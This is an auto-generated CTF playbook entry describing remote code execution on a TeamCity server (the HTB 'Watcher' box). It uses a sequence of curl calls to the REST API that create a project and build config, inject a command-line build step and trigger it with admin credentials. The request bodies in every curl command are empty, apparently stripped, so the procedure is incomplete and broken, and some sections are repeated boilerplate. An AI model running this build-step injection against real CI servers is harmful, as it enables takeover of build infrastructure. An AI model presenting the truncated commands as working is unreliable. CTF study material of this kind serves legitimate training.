# CTF Web - OAuth, SAML & Infrastructure Auth Attacks - TeamCity REST API RCE (Watcher HTB)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-143282E109147990`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-infra.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#teamcity-rest-api-rce-watcher-htb
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Exploits TeamCity admin credentials to achieve RCE (Remote Code Execution) through build step injection: Key insight: If build agent runs as root, all build steps execute as root. Check ps aux for build agent process ownership. TeamCity REST API provides full project/build management — admin credentials = RCE.

## Concept

Apply the documented TeamCity REST API RCE (Watcher HTB) technique when a challenge shows the same pattern.

## Objective

Apply the documented TeamCity REST API RCE (Watcher HTB) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Exploits TeamCity admin credentials to achieve RCE (Remote Code Execution) through build step injection: Key insight: If build agent runs as root, all build steps execute as root.
- TeamCity REST API RCE (Watcher HTB)

## Tools

curl

## Phases

### analysis: Recognize TeamCity REST API RCE (Watcher HTB)

Exploits TeamCity admin credentials to achieve RCE (Remote Code Execution) through build step injection: Key insight: If build agent runs as root, all build steps execute as root. Check ps aux for build agent process ownership. TeamCity REST API provides full project/build management — admin credentials = RCE.

### exploitation: TeamCity REST API RCE (Watcher HTB)

Apply the documented teamcity rest api rce (watcher htb) technique with challenge-specific parameters and inspect the result.

```bash
# 1. Create project
curl -X POST 'http://HOST:8111/httpAuth/app/rest/projects' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d ''

# 2. Create build config
curl -X POST 'http://HOST:8111/httpAuth/app/rest/projects/pwn/buildTypes' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d ''

# 3. Add command-line build step
curl -X POST 'http://HOST:8111/httpAuth/app/rest/buildTypes/id:rce/steps' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d '
    
    
  '

# 4. Trigger build
curl -X POST 'http://HOST:8111/httpAuth/app/rest/buildQueue' \
  -u 'USER:PASS' -H 'Content-Type: application/xml' \
  -d ''

# 5. Read build log for output
curl 'http://HOST:8111/httpAuth/downloadBuildLog.html?buildId=ID' -u 'USER:PASS'
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-infra.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-infra.md#teamcity-rest-api-rce-watcher-htb

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
